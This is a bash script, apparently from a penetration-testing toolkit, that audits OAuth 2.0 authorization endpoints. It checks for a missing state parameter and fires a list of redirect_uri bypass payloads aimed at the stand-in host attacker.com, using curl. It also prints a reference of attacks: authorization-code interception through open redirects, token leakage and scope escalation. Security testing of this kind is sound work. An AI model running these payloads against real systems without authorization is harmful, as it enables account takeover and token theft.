#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - OAuth 2.0 & OpenID Connect Auditor
#
# Usage:
#   ./oauth_tester.sh <AUTH_URL> [REDIRECT_URI] [OUTPUT_DIR]
#
# Examples:
#   ./oauth_tester.sh "http://10.10.10.10/oauth/authorize?client_id=app&redirect_uri=http://app.com/cb"
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

AUTH_URL="${1:-}"
BASE_REDIRECT="${2:-}"
OUT="${3:-/tmp/oauth_$(date +%s)}"

if [[ -z "$AUTH_URL" ]]; then
    echo "Usage: $0 <AUTH_URL> [BASE_REDIRECT_URI] [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10/oauth/authorize?client_id=test&redirect_uri=http://test.com/cb'"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       OAUTH 2.0 & OPENID CONNECT SECURITY AUDITOR        ║"
echo "║    Redirect_URI Bypass | CSRF State | Token Leakage     ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Auth URL : $AUTH_URL"
echo "Output   : $OUT"
echo

# ─────────────────────────────────────────────
# 1. State Parameter (CSRF) Audit
# ─────────────────────────────────────────────
label "1. STATE PARAMETER (OAUTH CSRF) AUDIT"

if [[ "$AUTH_URL" =~ state= ]]; then
    ok "State parameter present in authorization URL."
else
    hit "MISSING STATE PARAMETER! Vulnerable to OAuth CSRF Account Takeover."
fi
echo

# ─────────────────────────────────────────────
# 2. Redirect URI Bypass Fuzzing
# ─────────────────────────────────────────────
label "2. REDIRECT_URI FILTER BYPASS PROBING"

declare -a REDIRECT_BYPASSES=(
    "https://attacker.com"
    "http://localhost"
    "http://127.0.0.1"
    "https://target.com.attacker.com"
    "https://attacker.com/target.com"
    "https://target.com@attacker.com"
    "https://target.com%23@attacker.com"
    "https://target.com%26@attacker.com"
    "https://target.com/..;/attacker.com"
    "https://target.com/callback?extra=https://attacker.com"
)

info "Testing $((${#REDIRECT_BYPASSES[@]})) redirect_uri mutation payloads..."

for bypass in "${REDIRECT_BYPASSES[@]}"; do
    ENCODED=$(python3 -c "import urllib.parse, sys; print(urllib.parse.quote(sys.argv[1]))" "$bypass" 2>/dev/null || echo "$bypass")
    
    if [[ "$AUTH_URL" =~ redirect_uri= ]]; then
        TEST_URL=$(echo "$AUTH_URL" | sed "s|redirect_uri=[^&]*|redirect_uri=${ENCODED}|")
    else
        TEST_URL="${AUTH_URL}&redirect_uri=${ENCODED}"
    fi

    CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 "$TEST_URL" 2>/dev/null)
    
    if [[ "$CODE" =~ ^(200|302|301)$ ]]; then
        hit "PERMISSIVE REDIRECT_URI ACCEPTED (HTTP $CODE): $bypass"
        echo "  Vulnerable URL: $TEST_URL" >> "$OUT/redirect_hits.txt"
    fi
done
echo

# ─────────────────────────────────────────────
# 3. OAuth Attack Reference
# ─────────────────────────────────────────────
label "3. OAUTH 2.0 ATTACK REFERENCE GUIDE"
cat << 'OAUTHREF'
  [1] Authorization Code Interception via Open Redirect:
    # If redirect_uri=https://target.com/oauth/callback/../../redirect?to=http://attacker.com:
    # Code is appended: http://attacker.com?code=AUTHORIZATION_CODE -> Account Takeover!

  [2] Token Leakage in Referrer Header:
    # If response_type=token (Implicit Grant):
    # Access token in URL hash (#access_token=xyz) leaks when external resources (e.g. images) are loaded.

  [3] Scope Escalation / Parameter Manipulation:
    # Change scope=read to scope=read,write,admin or scope=all
    # Change response_type=code to response_type=token (downgrade to implicit flow)
OAUTHREF

echo
ok "OAuth security audit completed."
